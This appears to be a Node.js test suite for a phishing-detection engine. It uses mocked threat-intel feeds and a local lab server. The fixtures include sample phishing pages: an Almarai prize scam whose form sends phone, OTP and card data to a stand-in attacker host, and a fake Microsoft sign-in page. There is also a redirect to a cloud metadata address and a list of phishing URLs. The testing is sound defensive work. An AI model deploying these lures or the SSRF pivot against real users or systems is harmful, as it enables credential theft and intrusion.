import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import {
  runAdvancedPhishingAnalysis,
  resetPhishingEngineForTests,
  PHISHING_SCAN_STAGES
} from '../src/services/phishing/phishingEngine.js';
import {
  queryMultiSourceThreatIntel,
  resetThreatIntelCacheForTests
} from '../src/services/phishing/threatIntelFeeds.js';

// Helper: deterministic mock fetch for Threat Intelligence feeds + local HTTP lab passthrough
function createMockFetch({
  openPhishUrls = [],
  openPhishStatus = 200,
  urlhausListedUrls = [],
  urlhausStatus = 200,
  phishTankListed = [],
  phishTankStatus = 200,
  otxPulseHosts = {},
  otxStatus = 200,
  vtMaliciousHosts = {},
  gsbThreatUrls = []
} = {}) {
  return async (urlInput, init = {}) => {
    const urlStr = String(urlInput);

    // 1. OpenPhish mock
    if (urlStr.includes('openphish.com')) {
      if (openPhishStatus !== 200) return new Response('error', { status: openPhishStatus });
      return new Response(openPhishUrls.join('\n'), { status: 200 });
    }

    // 2. URLhaus mock
    if (urlStr.includes('urlhaus-api.abuse.ch')) {
      if (urlhausStatus !== 200) return new Response('error', { status: urlhausStatus });
      const bodyStr = String(init.body || '');
      const matched = urlhausListedUrls.some((u) => {
        try {
          const h = new URL(u).hostname;
          return bodyStr.includes(encodeURIComponent(h)) || bodyStr.includes(h) || bodyStr.includes(encodeURIComponent(u));
        } catch {
          return bodyStr.includes(u);
        }
      });
      return new Response(
        JSON.stringify(
          matched
            ? { query_status: 'ok', url_count: 1, urls: [{ threat: 'phishing_malware', url_status: 'online' }] }
            : { query_status: 'no_results' }
        ),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }

    // 3. PhishTank mock
    if (urlStr.includes('checkurl.phishtank.com')) {
      if (phishTankStatus !== 200) return new Response('error', { status: phishTankStatus });
      const bodyStr = String(init.body || '');
      const matched = phishTankListed.some((u) => bodyStr.includes(encodeURIComponent(u)) || bodyStr.includes(u));
      return new Response(
        JSON.stringify({ results: { in_database: matched, valid: matched, phish_id: matched ? '998877' : null } }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }

    // 4. AlienVault OTX mock
    if (urlStr.includes('otx.alienvault.com')) {
      if (otxStatus !== 200) return new Response('error', { status: otxStatus });
      const host = Object.keys(otxPulseHosts).find((h) => urlStr.includes(h));
      const count = host ? otxPulseHosts[host] : 0;
      return new Response(
        JSON.stringify({ pulse_info: { count } }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }

    // 5. VirusTotal mock
    if (urlStr.includes('virustotal.com')) {
      const hit = Object.values(vtMaliciousHosts)[0] || 0;
      return new Response(
        JSON.stringify({ data: { attributes: { last_analysis_stats: { malicious: hit, suspicious: 0, harmless: 65 } } } }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }

    // 6. Google Safe Browsing mock
    if (urlStr.includes('safebrowsing.googleapis.com')) {
      const bodyStr = String(init.body || '');
      const matched = gsbThreatUrls.some((u) => bodyStr.includes(u));
      return new Response(
        JSON.stringify(matched ? { matches: [{ threatType: 'SOCIAL_ENGINEERING' }] } : {}),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      );
    }

    // Pass local lab 127.0.0.1 HTTP requests to real Node fetch!
    if (urlStr.startsWith('http://127.0.0.1:')) {
      return fetch(urlInput, init);
    }

    // Block external live HTTP in deterministic tests
    throw new Error('Offline test mock: external host fetch disabled');
  };
}

// Local isolated HTTP test server (Prize Scam, Login Impersonation, Redirect Chain, SSRF Redirect, Clean Page)
function startLocalLabServer() {
  return new Promise((resolve) => {
    const server = http.createServer((req, res) => {
      if (req.url === '/almarai-giveaway') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`
          <!doctype html>
          <html>
            <head>
              <title>مسابقة المراعي الكبرى - Almarai Official Giveaway Winner!</title>
              <meta name="description" content="Congratulations! Complete the survey to claim your free prize gift." />
            </head>
            <body>
              <h1>تهانينا! ربحت جائزة المراعي — استبيان الفوز السريع</h1>
              <form action="https://collect-harvest-evil.org/steal" method="POST">
                <input type="text" name="phone" placeholder="رقم الهاتف" />
                <input type="text" name="otp" placeholder="رمز التحقق OTP" />
                <input type="text" name="card_number" placeholder="رقم البطاقة / CVV" />
                <button type="submit">استلم الجائزة</button>
              </form>
            </body>
          </html>
        `);
        return;
      }

      if (req.url === '/shortener-hop') {
        res.writeHead(302, { Location: '/ms-fake-login' });
        res.end();
        return;
      }

      if (req.url === '/ms-fake-login') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`
          <html>
            <head><title>Microsoft 365 Account Verification - Sign In</title></head>
            <body>
              <h2>Your Microsoft account will be suspended! Verify immediately.</h2>
              <form action="/submit" method="POST">
                <input type="email" name="email" />
                <input type="password" name="password" />
              </form>
            </body>
          </html>
        `);
        return;
      }

      if (req.url === '/ssrf-redirect') {
        res.writeHead(302, { Location: 'http://169.254.169.254/latest/meta-data/' });
        res.end();
        return;
      }

      res.writeHead(200, { 'Content-Type': 'text/html' });
      res.end('<html><head><title>Clean Documentation Portal</title></head><body><p>Welcome to our public notes.</p></body></html>');
    });

    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      resolve({ server, port: addr.port, baseUrl: `http://127.0.0.1:${addr.port}` });
    });
  });
}

test('Scenario 1: Known phishing URL matched in OpenPhish + URLhaus scores Critical (80-100) and emits all 8 real stages', async () => {
  resetPhishingEngineForTests();
  resetThreatIntelCacheForTests();
  const target = 'https://secure-microsoft-verify.top/oauth/login';
  const mockFetch = createMockFetch({
    openPhishUrls: [target],
    urlhausListedUrls: [target]
  });

  const stageEvents = [];
  const report = await runAdvancedPhishingAnalysis(target, {
    skipWebFetch: true,
    skipRdap: true,
    fetchImpl: mockFetch,
    onProgress: (ev) => stageEvents.push(ev)
  });

  assert.equal(report.riskTier, 'critical');
  assert.ok(report.riskScore >= 80, `Expected >= 80, got ${report.riskScore}`);
  assert.equal(report.riskLevel, 'high');
  assert.ok(report.threatIntelligence.matchedSources.length >= 2);
  assert.ok(report.brandImpersonation.some((b) => b.brand === 'Microsoft'));
  assert.ok(report.correlation.chains.some((c) => c.id === 'corr-ti-confirmed-campaign'));

  // Verify ALL 8 stages ran cleanly in exact order
  const completedStages = stageEvents.filter((e) => e.status === 'completed').map((e) => e.stageId);
  assert.deepEqual(completedStages, PHISHING_SCAN_STAGES.map((s) => s.id));
});

test('Scenario 2: Clean official company links & benign .xyz domain produce ZERO False Positives (0-19 Very Low)', async () => {
  resetPhishingEngineForTests();
  resetThreatIntelCacheForTests();
  const mockFetch = createMockFetch();

  const cleanUrls = [
    'https://www.almarai.com/',
    'https://login.microsoftonline.com/',
    'https://accounts.google.com/',
    'https://uomus.edu.iq/',
    'https://abc.xyz/',
    'https://clean-startup.xyz/'
  ];

  for (const url of cleanUrls) {
    const r = await runAdvancedPhishingAnalysis(url, {
      skipWebFetch: true,
      skipRdap: true,
      fetchImpl: mockFetch
    });
    assert.equal(r.riskTier, 'very_low', `Expected very_low for clean URL ${url}, got ${r.riskTier} (${r.riskScore})`);
    assert.ok(r.riskScore <= 19, `Clean URL ${url} scored ${r.riskScore} > 19!`);
    assert.equal(r.brandImpersonation.length, 0, `Clean URL ${url} falsely triggered brand impersonation`);
  }
});

test('Scenario 3: Brand impersonation (Almarai prize/PII page & Microsoft typosquatting) triggers Correlated Campaign', async () => {
  resetPhishingEngineForTests();
  resetThreatIntelCacheForTests();
  const { server, baseUrl } = await startLocalLabServer();
  const mockFetch = createMockFetch();

  try {
    // 3a. Local Almarai giveaway + OTP + card + external form exfiltration page
    const almaraiRes = await runAdvancedPhishingAnalysis(`${baseUrl}/almarai-giveaway`, {
      allowLocalLabForTests: true,
      skipRdap: true,
      fetchImpl: mockFetch
    });

    assert.ok(almaraiRes.contentAnalysis.inspected);
    assert.ok(almaraiRes.contentAnalysis.prizeLureSignals.length > 0);
    assert.ok(almaraiRes.contentAnalysis.personalDataSignals.length > 0);
    assert.ok(almaraiRes.contentAnalysis.externalFormActions.includes('collect-harvest-evil.org'));
    assert.ok(almaraiRes.brandImpersonation.some((b) => b.brand === 'Almarai'));
    assert.ok(almaraiRes.correlation.chains.some((c) => c.id === 'corr-brand-campaign'));
    assert.ok(almaraiRes.riskScore >= 80, `Expected >= 80 for correlated Almarai scam, got ${almaraiRes.riskScore}`);

    // 3b. Homoglyph typosquatting: rnicrosoft.com ("rn" -> "m")
    const typoRes = await runAdvancedPhishingAnalysis('https://rnicrosoft.com/verify-account', {
      skipWebFetch: true,
      skipRdap: true,
      fetchImpl: mockFetch
    });
    assert.ok(typoRes.brandImpersonation.some((b) => b.brand === 'Microsoft'));
    assert.ok(typoRes.riskScore >= 40, `Expected >= 40 for rnicrosoft.com, got ${typoRes.riskScore}`);
  } finally {
    server.close();
  }
});

test('Scenario 4: Redirect chain traces hops safely and inspects final Microsoft phishing login page without executing JS', async () => {
  resetPhishingEngineForTests();
  resetThreatIntelCacheForTests();
  const { server, baseUrl } = await startLocalLabServer();
  const mockFetch = createMockFetch();

  try {
    const r = await runAdvancedPhishingAnalysis(`${baseUrl}/shortener-hop`, {
      allowLocalLabForTests: true,
      skipRdap: true,
      fetchImpl: mockFetch
    });
    assert.equal(r.redirects.redirectCount, 1);
    assert.ok(r.finalUrl.endsWith('/ms-fake-login'));
    assert.equal(r.contentAnalysis.hasLoginForm, true);
    assert.equal(r.contentAnalysis.hasPasswordInput, true);
    assert.ok(r.brandImpersonation.some((b) => b.brand === 'Microsoft'));
    assert.ok(r.riskScore >= 60, `Expected >= 60 for redirect to fake MS login, got ${r.riskScore}`);
  } finally {
    server.close();
  }
});

test('Scenario 5: SSRF defense blocks private IPs (127.0.0.1, 169.254.169.254) and malicious redirects to metadata endpoints', async () => {
  resetPhishingEngineForTests();
  resetThreatIntelCacheForTests();
  const mockFetch = createMockFetch();

  // 5a. Direct metadata IP with allowLocalLabForTests: false (production mode)
  const metaRes = await runAdvancedPhishingAnalysis('http://169.254.169.254/latest/meta-data/', {
    allowLocalLabForTests: false,
    skipRdap: true,
    fetchImpl: mockFetch
  });
  assert.equal(metaRes.domainIntelligence.ssrfBlocked, true);
  assert.equal(metaRes.contentAnalysis.inspected, false);
  assert.ok(metaRes.indicators.some((i) => i.id === 'ssrf-blocked-destination'));

  // 5b. Redirect chain attempting to pivot into AWS/Cloud metadata IP 169.254.169.254
  const { server, baseUrl } = await startLocalLabServer();
  try {
    const hopSsrf = await runAdvancedPhishingAnalysis(`${baseUrl}/ssrf-redirect`, {
      allowLocalLabForTests: true, // allows 127.0.0.1 lab entry, STILL blocks 169.254.169.254!
      skipRdap: true,
      fetchImpl: mockFetch
    });
    assert.ok(hopSsrf.redirects.blockedReason && /blocked/i.test(hopSsrf.redirects.blockedReason));
    assert.equal(hopSsrf.contentAnalysis.inspected, false);
  } finally {
    server.close();
  }
});

test('Scenario 6: Unreachable URL and URL shortener handle failures gracefully without crashing or fabricating results', async () => {
  resetPhishingEngineForTests();
  resetThreatIntelCacheForTests();
  const mockFetch = createMockFetch();

  // Unreachable closed port
  const unreachable = await runAdvancedPhishingAnalysis('http://127.0.0.1:1/unreachable-test', {
    allowLocalLabForTests: true,
    skipRdap: true,
    fetchImpl: mockFetch
  });
  assert.equal(unreachable.contentAnalysis.inspected, false);
  assert.ok(unreachable.redirects.fetchError);

  // URL shortener indicator
  const shortener = await runAdvancedPhishingAnalysis('https://bit.ly/3xyzDemo', {
    skipWebFetch: true,
    skipRdap: true,
    fetchImpl: mockFetch
  });
  assert.ok(shortener.indicators.some((i) => i.id === 'url-shortener'));
});

test('Scenario 7: Multi-Source Threat Intel isolates failures & accurately distinguishes clean vs not_configured vs rate_limited vs error', async () => {
  resetThreatIntelCacheForTests();
  const savedVt = process.env.VIRUSTOTAL_API_KEY;
  const savedGsb = process.env.GOOGLE_SAFE_BROWSING_API_KEY;
  delete process.env.VIRUSTOTAL_API_KEY;
  delete process.env.GOOGLE_SAFE_BROWSING_API_KEY;

  try {
    const mockFetch = createMockFetch({
      openPhishStatus: 500, // error
      urlhausStatus: 429,   // rate_limited
      phishTankStatus: 200, // clean
      otxStatus: 200        // clean
    });

    const ti = await queryMultiSourceThreatIntel({
      url: 'https://example-check.org/',
      hostname: 'example-check.org',
      fetchImpl: mockFetch
    });

    const byId = Object.fromEntries(ti.sources.map((s) => [s.id, s]));
    assert.equal(byId.openphish.status, 'error');
    assert.equal(byId.urlhaus.status, 'rate_limited');
    assert.equal(byId.phishtank.status, 'clean');
    assert.equal(byId.alienvault_otx.status, 'clean');
    assert.equal(byId.virustotal.status, 'not_configured');
    assert.equal(byId.google_safe_browsing.status, 'not_configured');
    assert.equal(ti.sources.length, 6);
  } finally {
    if (savedVt !== undefined) process.env.VIRUSTOTAL_API_KEY = savedVt;
    if (savedGsb !== undefined) process.env.GOOGLE_SAFE_BROWSING_API_KEY = savedGsb;
  }
});

test('Scenario 8: Ground-Truth Benchmark — Measures real False Positive Rate (FPR) & False Negative Rate (FNR)', async () => {
  resetPhishingEngineForTests();
  resetThreatIntelCacheForTests();

  const knownPhishFeed = [
    'https://paypal-security-alert.tk/confirm',
    'http://198.51.100.77/zaincash-login'
  ];
  const mockFetch = createMockFetch({
    openPhishUrls: [knownPhishFeed[0]],
    urlhausListedUrls: [knownPhishFeed[1]]
  });

  // Labeled ground truth: malicious = true expects riskScore >= 40 (Medium/High/Critical); malicious = false expects riskScore < 40 (Very Low/Low)
  const dataset = [
    // 6 Malicious / Phishing samples
    { url: 'https://paypal-security-alert.tk/confirm', malicious: true },
    { url: 'http://198.51.100.77/zaincash-login', malicious: true },
    { url: 'http://login-verify.secure-update.xyz/microsoft-login', malicious: true },
    { url: 'https://rnicrosoft.com/account/verify', malicious: true },
    { url: 'https://almarai-free-gifts.top/claim-prize', malicious: true },
    { url: 'http://user@secure-apple-id.click/signin', malicious: true },
    // 6 Benign / Clean legitimate samples
    { url: 'https://www.almarai.com/', malicious: false },
    { url: 'https://login.microsoftonline.com/', malicious: false },
    { url: 'https://accounts.google.com/', malicious: false },
    { url: 'https://uomus.edu.iq/', malicious: false },
    { url: 'https://abc.xyz/', malicious: false },
    { url: 'https://random-clean-notes.org/articles/security', malicious: false }
  ];

  let tp = 0;
  let fp = 0;
  let tn = 0;
  let fn = 0;

  for (const item of dataset) {
    const r = await runAdvancedPhishingAnalysis(item.url, {
      skipWebFetch: true,
      skipRdap: true,
      fetchImpl: mockFetch
    });
    const predictedMalicious = r.riskScore >= 40;
    if (item.malicious && predictedMalicious) tp += 1;
    else if (!item.malicious && predictedMalicious) fp += 1;
    else if (!item.malicious && !predictedMalicious) tn += 1;
    else fn += 1;
  }

  const fpr = fp / (fp + tn);
  const fnr = fn / (fn + tp);
  console.log(`[Phishing Benchmark] TP=${tp} TN=${tn} FP=${fp} FN=${fn} | FPR=${(fpr * 100).toFixed(1)}% | FNR=${(fnr * 100).toFixed(1)}%`);

  assert.equal(fp, 0, `Expected 0 False Positives, got ${fp}`);
  assert.equal(fn, 0, `Expected 0 False Negatives, got ${fn}`);
});
